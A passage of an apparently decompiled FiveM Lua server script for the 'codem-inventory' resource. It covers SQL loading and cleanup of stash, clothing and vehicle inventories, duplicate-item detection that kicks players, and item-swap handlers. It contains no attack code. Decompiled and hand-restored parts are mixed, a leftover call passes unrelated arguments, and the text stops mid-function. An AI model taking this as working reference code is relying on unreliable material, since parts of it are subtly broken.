local L0_1, L1_1, L2_1, L3_1
Core = nil
L0_1 = Citizen
L0_1 = L0_1.CreateThread
function L1_1()
  local L0_2, L1_2
  L0_2 = GetCore
  L0_2 = L0_2()
  Core = L0_2
end

L0_1(L1_1)
L0_1 = {}
PlayerServerInventory = L0_1
L0_1 = {}
ServerGround = L0_1
L0_1 = {}
ServerStash = L0_1
L0_1 = {}
VehicleInventory = L0_1
L0_1 = {}
GloveBoxInventory = L0_1
L0_1 = {}
Identifier = L0_1
L0_1 = {}
ServerPlayerKey = L0_1
L0_1 = {}
cooldown = L0_1
L0_1 = {}
ClothingInventory = L0_1
function SetInventory(playerId)
  while Core == nil do
    Wait(0)
  end

  local framework = Config.Framework
  local numericId = tonumber(playerId)
  local identifier = GetIdentifier(numericId)
  if not identifier then return end

  local inventory = PlayerServerInventory[identifier].inventory
  if framework == "qb" or framework == "oldqb" then
    local xPlayer = GetPlayer(numericId)
    if xPlayer then
      xPlayer.Functions.SetPlayerData("items", inventory)
    end
  elseif framework == "esx" then
    local xPlayer = Core.GetPlayerFromId(numericId)
    if xPlayer then
      xPlayer.set("inv", inventory)
    end
  end
end

L0_1 = Citizen
L0_1 = L0_1.CreateThread
function L1_1()
  local L0_2, L1_2, L2_2, L3_2, L4_2, L5_2
  L0_2 = Citizen
  L0_2 = L0_2.Wait
  L1_2 = 15000
  L0_2(L1_2)
  L0_2 = GetResourceState
  L1_2 = "qb-weapons"
  L0_2 = L0_2(L1_2)
  if "started" == L0_2 then
    L0_2 = 1
    L1_2 = 20
    L2_2 = 1
    for L3_2 = L0_2, L1_2, L2_2 do
      L4_2 = print
      L5_2 = "PLS DELETE QB-WEAPONS RESOURCE"
      L4_2(L5_2)
    end
  end
end

L0_1(L1_1)
L0_1 = Citizen
L0_1 = L0_1.CreateThread
function L1_1()
  local L0_2, L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2
  L0_2 = Citizen
  L0_2 = L0_2.Wait
  L1_2 = 5000
  L0_2(L1_2)
  L0_2 = GetResourceState
  L1_2 = "qb-smallresources"
  L0_2 = L0_2(L1_2)
  if "started" == L0_2 then
    L0_2 = "client/weapdraw.lua"
    L1_2 = LoadResourceFile
    L2_2 = "qb-smallresources"
    L3_2 = L0_2
    L1_2 = L1_2(L2_2, L3_2)
    if not L1_2 then
      return
    end
    L2_2 = 1
    L3_2 = 20
    L4_2 = 1
    for L5_2 = L2_2, L3_2, L4_2 do
      L6_2 = print
      L7_2 = "PLS DELETE QB-SMALLRESOURCES/CLIENT/WEAPDRAW.LUA"
      L6_2(L7_2)
    end
  end
end

L0_1(L1_1)
L0_1 = Citizen
L0_1 = L0_1.CreateThread
function L1_1()
  local L0_2, L1_2
end

L0_1(L1_1)
L0_1 = AddEventHandler
L1_1 = "onResourceStart"
function L2_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2
  while true do
    L1_2 = Core
    if nil ~= L1_2 then
      break
    end
    L1_2 = Wait
    L2_2 = 0
    L1_2(L2_2)
  end
  L1_2 = GetCurrentResourceName
  L1_2 = L1_2()
  if A0_2 ~= L1_2 then
    return
  end
  L1_2 = Config
  L1_2 = L1_2.Framework
  if "qb" ~= L1_2 then
    L1_2 = Config
    L1_2 = L1_2.Framework
    if "oldqb" ~= L1_2 then
      goto lbl_35
    end
  end
  L1_2 = Core
  L1_2 = L1_2.Functions
  L1_2 = L1_2.GetQBPlayers
  L1_2 = L1_2()
  L2_2 = pairs
  L3_2 = L1_2
  L2_2, L3_2, L4_2, L5_2 = L2_2(L3_2)
  for L6_2 in L2_2, L3_2, L4_2, L5_2 do
    L7_2 = SetMethods
    L8_2 = L6_2
    L7_2(L8_2)
  end
  ::lbl_35::
end

L0_1(L1_1, L2_1)
L0_1 = Citizen
L0_1 = L0_1.CreateThread
function L1_1()
  local L0_2, L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2
  L0_2 = ExecuteSql
  L1_2 = "SELECT * FROM `codem_new_stash`"
  L0_2 = L0_2(L1_2)
  L1_2 = 0
  L2_2 = 1
  L3_2 = #L0_2
  L4_2 = 1
  for L5_2 = L2_2, L3_2, L4_2 do
    L6_2 = L0_2[L5_2]
    L7_2 = json
    L7_2 = L7_2.decode
    L8_2 = L6_2.inventory
    if not L8_2 then
      L8_2 = "{}"
    end
    L7_2 = L7_2(L8_2)
    L8_2 = next
    L9_2 = L7_2
    L8_2 = L8_2(L9_2)
    if nil == L8_2 then
      L8_2 = ExecuteSql
      L9_2 = "DELETE FROM `codem_new_stash` WHERE `stashname` = @stashname"
      L10_2 = {}
      L11_2 = L6_2.stashname
      L10_2["@stashname"] = L11_2
      L8_2(L9_2, L10_2)
      L1_2 = L1_2 + 1
    else
      L8_2 = ServerStash
      L9_2 = L6_2.stashname
      L10_2 = {}
      L11_2 = L6_2.stashname
      L10_2.stashname = L11_2
      L10_2.inventory = L7_2
      L8_2[L9_2] = L10_2
    end
  end
  if L1_2 > 0 then
    L2_2 = print
    L3_2 = "^2 Deleted empty stash records, count: "
    L4_2 = L1_2
    L5_2 = " ^0"
    L3_2 = L3_2 .. L4_2 .. L5_2
    L2_2(L3_2)
  end
end

L0_1(L1_1)
L0_1 = Citizen
L0_1 = L0_1.CreateThread
function L1_1()
  local L0_2, L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2
  L0_2 = Config
  L0_2 = L0_2.ItemClothingSystem
  if L0_2 then
    L0_2 = ExecuteSql
    L1_2 = "SELECT * FROM `codem_new_clothingsitem`"
    L0_2 = L0_2(L1_2)
    L1_2 = 0
    L2_2 = 1
    L3_2 = #L0_2
    L4_2 = 1
    for L5_2 = L2_2, L3_2, L4_2 do
      L6_2 = L0_2[L5_2]
      L7_2 = json
      L7_2 = L7_2.decode
      L8_2 = L6_2.inventory
      if not L8_2 then
        L8_2 = "{}"
      end
      L7_2 = L7_2(L8_2)
      L8_2 = next
      L9_2 = L7_2
      L8_2 = L8_2(L9_2)
      if nil == L8_2 then
        L8_2 = ExecuteSql
        L9_2 = "DELETE FROM `codem_new_clothingsitem` WHERE `identifier` = @identifier"
        L10_2 = {}
        L11_2 = L6_2.identifier
        L10_2["@identifier"] = L11_2
        L8_2(L9_2, L10_2)
        L1_2 = L1_2 + 1
      else
        L8_2 = ClothingInventory
        L9_2 = L6_2.identifier
        L10_2 = {}
        L11_2 = L6_2.identifier
        L10_2.identifier = L11_2
        L10_2.inventory = L7_2
        L8_2[L9_2] = L10_2
      end
    end
    if L1_2 > 0 then
      L2_2 = print
      L3_2 = "^2Deleted empty clothing data records, count: "
      L4_2 = L1_2
      L5_2 = "^0"
      L3_2 = L3_2 .. L4_2 .. L5_2
      L2_2(L3_2)
    end
    L2_2 = pairs
    L3_2 = GetPlayers
    L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2 = L3_2()
    L2_2, L3_2, L4_2, L5_2 = L2_2(L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2)
    for L6_2, L7_2 in L2_2, L3_2, L4_2, L5_2 do
      L8_2 = tonumber
      L9_2 = L7_2
      L8_2 = L8_2(L9_2)
      L9_2 = GetIdentifier
      L10_2 = L8_2
      L9_2 = L9_2(L10_2)
      L10_2 = ClothingInventory
      L10_2 = L10_2[L9_2]
      if L10_2 then
        L10_2 = TriggerClientEvent
        L11_2 = "codem-inventory:loadclothingdata"
        L12_2 = tonumber
        L13_2 = L8_2
        L12_2 = L12_2(L13_2)
        L13_2 = ClothingInventory
        L13_2 = L13_2[L9_2]
        L13_2 = L13_2.inventory
        L10_2(L11_2, L12_2, L13_2)
      end
    end
  end
end

L0_1(L1_1)
L0_1 = Citizen
L0_1 = L0_1.CreateThread
function L1_1()
  local L0_2, L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2
  L0_2 = ExecuteSql
  L1_2 = "SELECT * FROM `codem_new_vehicleandglovebox`"
  L0_2 = L0_2(L1_2)
  L1_2 = 0
  L2_2 = 1
  L3_2 = #L0_2
  L4_2 = 1
  for L5_2 = L2_2, L3_2, L4_2 do
    L6_2 = L0_2[L5_2]
    L7_2 = string
    L7_2 = L7_2.lower
    L8_2 = string
    L8_2 = L8_2.gsub
    L9_2 = L6_2.plate
    L10_2 = "%s+"
    L11_2 = ""
    L8_2, L9_2, L10_2, L11_2, L12_2, L13_2 = L8_2(L9_2, L10_2, L11_2)
    L7_2 = L7_2(L8_2, L9_2, L10_2, L11_2, L12_2, L13_2)
    L8_2 = L6_2.plate
    if L7_2 ~= L8_2 then
      L8_2 = ExecuteSql
      L9_2 = "UPDATE `codem_new_vehicleandglovebox` SET `plate` = @correctedPlate WHERE `plate` = @originalPlate"
      L10_2 = {}
      L10_2["@correctedPlate"] = L7_2
      L11_2 = L6_2.plate
      L10_2["@originalPlate"] = L11_2
      L8_2(L9_2, L10_2)
    end
    L8_2 = json
    L8_2 = L8_2.decode
    L9_2 = L6_2.trunk
    if not L9_2 then
      L9_2 = "{}"
    end
    L8_2 = L8_2(L9_2)
    L9_2 = json
    L9_2 = L9_2.decode
    L10_2 = L6_2.glovebox
    if not L10_2 then
      L10_2 = "{}"
    end
    L9_2 = L9_2(L10_2)
    L10_2 = next
    L11_2 = L8_2
    L10_2 = L10_2(L11_2)
    if nil == L10_2 then
      L10_2 = next
      L11_2 = L9_2
      L10_2 = L10_2(L11_2)
      if nil == L10_2 then
        L10_2 = ExecuteSql
        L11_2 = "DELETE FROM `codem_new_vehicleandglovebox` WHERE `plate` = @plate"
        L12_2 = {}
        L13_2 = L6_2.plate
        L12_2["@plate"] = L13_2
        L10_2(L11_2, L12_2)
        L1_2 = L1_2 + 1
      end
    else
      L10_2 = next
      L11_2 = L8_2
      L10_2 = L10_2(L11_2)
      if nil ~= L10_2 then
        L10_2 = VehicleInventory
        L11_2 = {}
        L11_2.plate = L7_2
        L11_2.trunk = L8_2
        L10_2[L7_2] = L11_2
      end
      L10_2 = next
      L11_2 = L9_2
      L10_2 = L10_2(L11_2)
      if nil ~= L10_2 then
        L10_2 = GloveBoxInventory
        L11_2 = {}
        L11_2.plate = L7_2
        L11_2.glovebox = L9_2
        L10_2[L7_2] = L11_2
      end
    end
  end
  if L1_2 > 0 then
    L2_2 = print
    L3_2 = "^2 DELETED EMPTY VEHICLE SQL, COUNT : "
    L4_2 = L1_2
    L5_2 = "^0"
    L3_2 = L3_2 .. L4_2 .. L5_2
    L2_2(L3_2)
  end
end

L0_1(L1_1)
L0_11111 = {}
function L1_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2
  L1_2 = tonumber
  L2_2 = A0_2
  L1_2 = L1_2(L2_2)
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    return
  end
  L3_2 = PlayerServerInventory
  L3_2 = L3_2[L2_2]
  if L3_2 then
    L3_2 = PlayerServerInventory
    L3_2 = L3_2[L2_2]
    L3_2 = L3_2.inventory
  end
  if not L3_2 then
    return
  end
  if L2_2 then
    L4_2 = L0_11111
    L4_2 = L4_2[L1_2]
    if not L4_2 then
      goto lbl_36
    end
    L4_2 = os
    L4_2 = L4_2.time
    L4_2 = L4_2()
    L5_2 = L0_11111
    L5_2 = L5_2[L1_2]
    L4_2 = L4_2 - L5_2
    L5_2 = 600
    if not (L4_2 < L5_2) then
      goto lbl_36
    end
  end
  do return end
  ::lbl_36::
  L4_2 = L0_11111
  L5_2 = os
  L5_2 = L5_2.time
  L5_2 = L5_2()
  L4_2[L1_2] = L5_2
  L4_2 = {}
  L5_2 = pairs
  L6_2 = L3_2
  L5_2, L6_2, L7_2, L8_2 = L5_2(L6_2)
  for L9_2, L10_2 in L5_2, L6_2, L7_2, L8_2 do
    L11_2 = L10_2.info
    if L11_2 then
      L11_2 = L10_2.info
      L11_2 = L11_2.series
      if L11_2 then
        L11_2 = L10_2.info
        L11_2 = L11_2.series
        L11_2 = L4_2[L11_2]
        if not L11_2 then
          L11_2 = L10_2.info
          L11_2 = L11_2.series
          L12_2 = {}
          L4_2[L11_2] = L12_2
        end
        L11_2 = table
        L11_2 = L11_2.insert
        L12_2 = L10_2.info
        L12_2 = L12_2.series
        L12_2 = L4_2[L12_2]
        L13_2 = L10_2
        L11_2(L12_2, L13_2)
      end
    end
  end
  L5_2 = pairs
  L6_2 = L4_2
  L5_2, L6_2, L7_2, L8_2 = L5_2(L6_2)
  for L9_2, L10_2 in L5_2, L6_2, L7_2, L8_2 do
    L11_2 = #L10_2
    if L11_2 > 1 then
      L11_2 = print
      L12_2 = "Duplicate items detected for series: "
      L13_2 = L9_2
      L14_2 = ". Count: "
      L15_2 = #L10_2
      L16_2 = " Player: "
      L17_2 = GetName
      L18_2 = L1_2
      L17_2 = L17_2(L18_2)
      L12_2 = L12_2 .. L13_2 .. L14_2 .. L15_2 .. L16_2 .. L17_2
      L11_2(L12_2)
      L11_2 = Config
      L11_2 = L11_2.UseDiscordWebhooks
      if L11_2 then
        L11_2 = {}
        L12_2 = GetName
        L13_2 = L1_2
        L12_2 = L12_2(L13_2)
        L13_2 = "-"
        L14_2 = L1_2
        L12_2 = L12_2 .. L13_2 .. L14_2
        L11_2.playername = L12_2
        L11_2.reason = "DUPLICATE ITEMS DETECTED"
        L12_2 = L10_2[1]
        L12_2 = L12_2.name
        L11_2.itemname = L12_2
        L12_2 = L10_2[1]
        L12_2 = L12_2.info
        if not L12_2 then
          L12_2 = nil
        end
        L11_2.info = L12_2
        L11_2.amount = 1
        L12_2 = TriggerEvent
        L13_2 = "codem-inventory:CreateLog"
        L14_2 = "DUPLICATE ITEMS"
        L15_2 = "green"
        L16_2 = L11_2
        L17_2 = L1_2
        L18_2 = "cheater"
        L12_2(L13_2, L14_2, L15_2, L16_2, L17_2, L18_2)
        L12_2 = DropPlayer
        L13_2 = L1_2
        L14_2 = "Duplicate Player Inventory"
        L12_2(L13_2, L14_2)
      end
    end
  end
end

CheckDupliceteItems = L1_1

RegisterServerEvent("codem-inventory:server:loadPlayerInventory")
AddEventHandler("codem-inventory:server:loadPlayerInventory", function()
  local playerId = tonumber(source)
  local identifier = GetIdentifier(playerId)
  local player = GetPlayer(playerId)

  if not identifier then
    TriggerClientEvent(
      "codem-inventory:client:notification",
      playerId,
      Locales[Config.Language].notification.IDENTIFIERNOTFOUND
    )
    return
  end


  if Config.Framework == "qb" or Config.Framework == "oldqb" then
    local items = player.PlayerData.items
    if PlayerServerInventory[identifier] and PlayerServerInventory[identifier].inventory then
      Identifier[tonumber(playerId)] = identifier
      PlayerServerInventory[identifier].inventory = items
    else
      Identifier[tonumber(playerId)] = identifier
      PlayerServerInventory[identifier] = {
        identifier = identifier,
        inventory = items
      }
    end


    if Config.ItemClothingSystem then
      if not ClothingInventory[identifier] then
        ClothingInventory[identifier] = { identifier = identifier, inventory = {} }
      end
      TriggerClientEvent(
        "codem-inventory:loadclothingdata",
        playerId,
        ClothingInventory[identifier].inventory
      )
    end


    if Config.CashItem then
      local cash = GetPlayerMoney(playerId, "cash")
      SetInventoryItems(playerId, "cash", cash)
    end

    CheckDupliceteItems(playerId)
  end

  if Config.Framework == "esx" or Config.Framework == "oldesx" then
    local items = LoadInventory(playerId, identifier)
    if PlayerServerInventory[identifier] then
      Identifier[tonumber(playerId)] = identifier
      PlayerServerInventory[identifier].inventory = items
    else
      Identifier[tonumber(playerId)] = identifier
      PlayerServerInventory[identifier] = { identifier = identifier, inventory = items }
    end


    if Config.ItemClothingSystem then
      if not ClothingInventory[identifier] then
        ClothingInventory[identifier] = { identifier = identifier, inventory = {} }
      end
      TriggerClientEvent(
        "codem-inventory:loadclothingdata",
        playerId,
        ClothingInventory[identifier].inventory
      )
    end


    if Config.CashItem then
      local cash = GetPlayerMoney(playerId, "cash")
      SetInventoryItems(playerId, "cash", cash)
    end

    CheckDupliceteItems(playerId)
  end

  TriggerClientEvent("codem-inventory:client:loadClientInventory", playerId, PlayerServerInventory[identifier].inventory)
  TriggerLatentClientEvent("codem-inventory:client:loadAllVehicleInventory", playerId, 50000, VehicleInventory)
  -- TriggerClientEvent("codem-inventory:client:loadAllVehicleInventory", playerId, VehicleInventory)
  TriggerClientEvent("codem-inventory:client:loadAllGround", playerId, ServerGround)
  TriggerClientEvent("codem-inventory:client:loadAllVehicleGlovebox", playerId, GloveBoxInventory)

  ServerPlayerKey[playerId] = "CODEM" ..math.random(10000, 999999999) .. "saas" .. math.random(10000, 999999999) .. "KEY"
  TriggerClientEvent("codem-inventory:client:setkey", playerId, ServerPlayerKey[playerId])
end)

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:checkPlayerItemForSwap"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2
  L1_2 = source
  L2_2 = tonumber
  L3_2 = L1_2
  L2_2 = L2_2(L3_2)
  L3_2 = Identifier
  L3_2 = L3_2[L2_2]
  if not L3_2 then
    L4_2 = TriggerClientEvent
    L5_2 = "codem-inventory:client:notification"
    L6_2 = L1_2
    L7_2 = Locales
    L8_2 = Config
    L8_2 = L8_2.Language
    L7_2 = L7_2[L8_2]
    L7_2 = L7_2.notification
    L7_2 = L7_2.IDENTIFIERNOTFOUND
    L4_2(L5_2, L6_2, L7_2)
    return
  end
  L4_2 = cooldown
  L4_2 = L4_2[L2_2]
  if L4_2 then
    return
  else
    L4_2 = cooldown
    L4_2[L2_2] = true
    L4_2 = SetTimeout
    L5_2 = 600
    function L6_2()
      local L0_3, L1_3
      L0_3 = cooldown
      L1_3 = L2_2
      L0_3[L1_3] = nil
    end

    L4_2(L5_2, L6_2)
  end
  L4_2 = PlayerServerInventory
  L4_2 = L4_2[L3_2]
  if L4_2 then
    L4_2 = PlayerServerInventory
    L4_2 = L4_2[L3_2]
    L4_2 = L4_2.inventory
  end
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.PLAYERINVENTORYNOTFOUND
    L5_2(L6_2, L7_2, L8_2)
    L5_2 = debugprint
    L6_2 = "D\196\176KKAT ENVANTER BULUNAMADI 245 SATIR"
    L5_2(L6_2)
    return
  end
  L5_2 = tostring
  L6_2 = A0_2.oldSlot
  L5_2 = L5_2(L6_2)
  L6_2 = tostring
  L7_2 = A0_2.newSlot
  L6_2 = L6_2(L7_2)
  L7_2 = L4_2[L5_2]
  if L7_2 then
    L4_2[L6_2] = L7_2
    L8_2 = L4_2[L6_2]
    L8_2.slot = L6_2
    L4_2[L5_2] = nil
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:ChangeSwapItem"
    L10_2 = L1_2
    L11_2 = A0_2.oldSlot
    L12_2 = A0_2.newSlot
    L8_2(L9_2, L10_2, L11_2, L12_2)
    L8_2 = SetInventory
    L9_2 = L1_2
    L8_2(L9_2)
  end
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:checkPlayerItemForSwapTargetItem"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2
  L1_2 = tonumber
  L2_2 = source
  L1_2 = L1_2(L2_2)
  L2_2 = Identifier
  L3_2 = tonumber
  L4_2 = L1_2
  L3_2 = L3_2(L4_2)
  L2_2 = L2_2[L3_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = cooldown
  L4_2 = tonumber
  L5_2 = L1_2
  L4_2 = L4_2(L5_2)
  L3_2 = L3_2[L4_2]
  if L3_2 then
    return
  else
    L3_2 = cooldown
    L4_2 = tonumber
    L5_2 = L1_2
    L4_2 = L4_2(L5_2)
    L3_2[L4_2] = true
    L3_2 = SetTimeout
    L4_2 = 1000
    function L5_2()
      local L0_3, L1_3, L2_3
      L0_3 = cooldown
      L1_3 = tonumber
      L2_3 = L1_2
      L1_3 = L1_3(L2_3)
      L0_3[L1_3] = nil
    end

    L3_2(L4_2, L5_2)
  end
  L3_2 = PlayerServerInventory
  L3_2 = L3_2[L2_2]
  if L3_2 then
    L3_2 = PlayerServerInventory
    L3_2 = L3_2[L2_2]
    L3_2 = L3_2.inventory
  end
  if not L3_2 then
    L4_2 = debugprint
    L5_2 = "D\196\176KKAT ENVANTER BULUNAMADI 319 SATIR"
    L4_2(L5_2)
    return
  end
  if L3_2 then
    L4_2 = tostring
    L5_2 = A0_2.oldSlot
    L4_2 = L4_2(L5_2)
    L4_2 = L3_2[L4_2]
    L5_2 = tostring
    L6_2 = A0_2.newSlot
    L5_2 = L5_2(L6_2)
    L5_2 = L3_2[L5_2]
    if L4_2 and L5_2 then
      L6_2 = L4_2.name
      L7_2 = L5_2.name
      if L6_2 == L7_2 then
        L6_2 = L4_2.unique
        if not L6_2 then
          L6_2 = L5_2.unique
          if not L6_2 then
            goto lbl_111
          end
        end
        L6_2 = tostring
        L7_2 = A0_2.oldSlot
        L6_2 = L6_2(L7_2)
        L3_2[L6_2] = L5_2
        L6_2 = tostring
        L7_2 = A0_2.oldSlot
        L6_2 = L6_2(L7_2)
        L6_2 = L3_2[L6_2]
        L7_2 = tostring
        L8_2 = A0_2.oldSlot
        L7_2 = L7_2(L8_2)
        L6_2.slot = L7_2
        L6_2 = tostring
        L7_2 = A0_2.newSlot
        L6_2 = L6_2(L7_2)
        L3_2[L6_2] = L4_2
        L6_2 = tostring
        L7_2 = A0_2.newSlot
        L6_2 = L6_2(L7_2)
        L6_2 = L3_2[L6_2]
        L7_2 = tostring
        L8_2 = A0_2.newSlot
        L7_2 = L7_2(L8_2)
        L6_2.slot = L7_2
        L6_2 = TriggerClientEvent
        L7_2 = "codem-inventory:client:ChangeSwapItemTargetItem"
        L8_2 = L1_2
        L9_2 = A0_2.oldSlot
        L10_2 = A0_2.newSlot
        L6_2(L7_2, L8_2, L9_2, L10_2)
        L6_2 = SetInventory
        L7_2 = L1_2
        L6_2(L7_2)
        goto lbl_171
        ::lbl_111::
        L6_2 = tostring
        L7_2 = A0_2.newSlot
        L6_2 = L6_2(L7_2)
        L6_2 = L3_2[L6_2]
        L7_2 = tostring
        L8_2 = A0_2.newSlot
        L7_2 = L7_2(L8_2)
        L7_2 = L3_2[L7_2]
        L7_2 = L7_2.amount
        L8_2 = L4_2.amount
        L7_2 = L7_2 + L8_2
        L6_2.amount = L7_2
        L6_2 = tostring
        L7_2 = A0_2.oldSlot
        L6_2 = L6_2(L7_2)
        L3_2[L6_2] = nil
        L6_2 = TriggerClientEvent
        L7_2 = "codem-inventory:client:ChangeSwapItemSimilarItem"
        L8_2 = L1_2
        L9_2 = A0_2.oldSlot
        L10_2 = A0_2.newSlot
        L6_2(L7_2, L8_2, L9_2, L10_2)
        L6_2 = SetInventory
        L7_2 = L1_2
        L6_2(L7_2)
      else
        L6_2 = tostring
        L7_2 = A0_2.oldSlot
        L6_2 = L6_2(L7_2)
        L3_2[L6_2] = L5_2
        L6_2 = tostring
        L7_2 = A0_2.oldSlot
        L6_2 = L6_2(L7_2)
        L6_2 = L3_2[L6_2]
        L7_2 = tostring
        L8_2 = A0_2.oldSlot
        L7_2 = L7_2(L8_2)
        L6_2.slot = L7_2
        L6_2 = tostring
        L7_2 = A0_2.newSlot
        L6_2 = L6_2(L7_2)
        L3_2[L6_2] = L4_2
        L6_2 = tostring
        L7_2 = A0_2.newSlot
        L6_2 = L6_2(L7_2)
        L6_2 = L3_2[L6_2]
        L7_2 = tostring
        L8_2 = A0_2.newSlot
        L7_2 = L7_2(L8_2)
        L6_2.slot = L7_2
        L6_2 = TriggerClientEvent
        L7_2 = "codem-inventory:client:ChangeSwapItemTargetItem"
        L8_2 = L1_2
        L9_2 = A0_2.oldSlot
        L10_2 = A0_2.newSlot
        L6_2(L7_2, L8_2, L9_2, L10_2)
        L6_2 = SetInventory
        L7_2 = L1_2
        L6_2(L7_2)
      end
      ::lbl_171::
      L6_2 = Citizen
      L6_2 = L6_2.Wait
      L7_2 = 1000
      L6_2(L7_2)
    else
      L6_2 = Citizen
      L6_2 = L6_2.Wait
      L7_2 = 1000
      L6_2(L7_2)
      L6_2 = TriggerClientEvent
      L7_2 = "codem-inventory:client:notification"
      L8_2 = L1_2
      L9_2 = Locales
      L10_2 = Config
      L10_2 = L10_2.Language
      L9_2 = L9_2[L10_2]
      L9_2 = L9_2.notification
      L9_2 = L9_2.ITEMNOTFOUND
      L6_2(L7_2, L8_2, L9_2)
    end
  end
end

RegisterServerEvent("codem-inventory:SwapGroundToInventory")
AddEventHandler("codem-inventory:SwapGroundToInventory", function(data, groundID)
  local src = source
  local playerID = Identifier[src]

  if not playerID or not ServerGround[groundID] then
    TriggerClientEvent("codem-inventory:client:notification", src,
      Locales[Config.Language].notification.IDENTIFIERNOTFOUND)
    return
  end

  local playerInventory = PlayerServerInventory[playerID] and PlayerServerInventory[playerID].inventory
  if not playerInventory then
    TriggerClientEvent("codem-inventory:client:notification", src,
      Locales[Config.Language].notification.PLAYERINVENTORYNOTFOUND)
    return
  end

  local groundItem = ServerGround[groundID].inventory[tostring(data.oldSlot)]
  if not groundItem then
    TriggerClientEvent("codem-inventory:client:notification", src,
      Locales[Config.Language].notification.ITEMNOTFOUND)
    return
  end

  if not CheckInventoryWeight(playerInventory, groundItem.weight * groundItem.amount, Config.MaxWeight) then
    TriggerClientEvent("codem-inventory:client:notification", src,
      Locales[Config.Language].notification.INVENTORYISFULL)
    return
  end

  if groundItem.type == "bag" then
    local bagCount = tonumber(CheckBagItem(src))
    if bagCount > tonumber(Config.MaxBackPackItem) then
      TriggerClientEvent("codem-inventory:client:notification", src,
        Locales[Config.Language].notification.MAXBAGPACKITEM)
      return
    end
  end

  local function addItemToInventory(slot, item)
    local existingItem = playerInventory[slot]

    if existingItem and (existingItem.name ~= item.name or item.unique) then
      local emptySlot = FindFirstEmptySlot(playerInventory, Config.MaxSlots)
      if not emptySlot then
        TriggerClientEvent("codem-inventory:client:notification", src,
          Locales[Config.Language].notification.NOEMPTYSLOTAVILABLEYOUR)
        return
      end
      slot = tostring(emptySlot)
    end

    if playerInventory[slot] and playerInventory[slot].name == item.name and not item.unique then
      playerInventory[slot].amount = playerInventory[slot].amount + item.amount
    else
      slot = slot or FindFirstEmptySlot(playerInventory, Config.MaxSlots)
      if not slot then
        TriggerClientEvent("codem-inventory:client:notification", src,
          Locales[Config.Language].notification.NOEMPTYSLOTAVILABLEYOUR)
        return
      end
      slot = tostring(slot)
      item.slot = slot
      playerInventory[slot] = item
    end

    TriggerClientEvent("codem-inventory:client:additem", src, slot, playerInventory[slot])

    if Config.UseDiscordWebhooks then
      local logData = {
        playername = GetName(src) .. "-" .. src,
        itemname = item.label,
        info = item.info or nil,
        amount = item.amount,
        reason = Locales[Config.Language].notification.GROUNDTOINVENTORY
      }
      TriggerEvent("codem-inventory:CreateLog",
        Locales[Config.Language].notification.ADDITEMS, "green", logData, src)
    end
  end

  addItemToInventory(tostring(data.newSlot), groundItem)

  ServerGround[groundID].inventory[data.oldSlot] = nil
  if not next(ServerGround[groundID].inventory) then
    ServerGround[groundID] = nil
    TriggerClientEvent("codem-inventory:client:removeGroundTable", -1, groundID)
  else
    TriggerClientEvent("codem-inventory:client:SetGroundTable", -1, groundID,
      ServerGround[groundID].coord, ServerGround[groundID].inventory)
  end

  if Config.CashItem and groundItem.name == "cash" then
    AddMoney(src, "cash", groundItem.amount)
  else
    SetInventory(src)
  end

  TriggerClientEvent("codem-inventory:dropanim", src)
end)


L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:SwapInventoryToGround"
function L3_1(A0_2, A1_2)
  local L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2
  L2_2 = tonumber
  L3_2 = source
  L2_2 = L2_2(L3_2)
  L3_2 = Identifier
  L3_2 = L3_2[L2_2]
  if not L3_2 then
    L4_2 = TriggerClientEvent
    L5_2 = "codem-inventory:client:notification"
    L6_2 = L2_2
    L7_2 = Locales
    L8_2 = Config
    L8_2 = L8_2.Language
    L7_2 = L7_2[L8_2]
    L7_2 = L7_2.notification
    L7_2 = L7_2.IDENTIFIERNOTFOUND
    L4_2(L5_2, L6_2, L7_2)
    return
  end
  L4_2 = tostring
  L5_2 = A0_2.oldSlot
  L4_2 = L4_2(L5_2)
  A0_2.oldSlot = L4_2
  L4_2 = tostring
  L5_2 = A0_2.newSlot
  L4_2 = L4_2(L5_2)
  A0_2.newSlot = L4_2
  L4_2 = PlayerServerInventory
  L4_2 = L4_2[L3_2]
  if L4_2 then
    L4_2 = PlayerServerInventory
    L4_2 = L4_2[L3_2]
    L4_2 = L4_2.inventory
  end
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L2_2
    L8_2 = Locales
    L9_2 = Config
